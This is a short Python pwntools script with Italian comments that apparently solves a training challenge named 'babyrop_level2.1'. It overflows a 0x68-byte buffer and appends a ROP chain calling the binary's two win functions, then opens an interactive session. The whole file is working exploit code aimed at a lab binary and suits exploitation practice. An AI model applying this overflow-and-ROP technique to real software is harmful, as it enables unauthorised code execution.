from pwn import *
context.arch = 'amd64'

elf = ELF("/challenge/babyrop_level2.1")

io = elf.process() #starto processo

buff_addr = 0x68 #sec param read ghidra

rop = ROP(elf) #creiamo l'oggetto ROP

rop.win_stage_1() #chiamaiamo le due funzioni in sequenza
rop.win_stage_2()

PAYLOAD = b'A'*buff_addr + rop.chain() #sovrascrivo addr e compilo la catena

io.send(PAYLOAD)

io.interactive()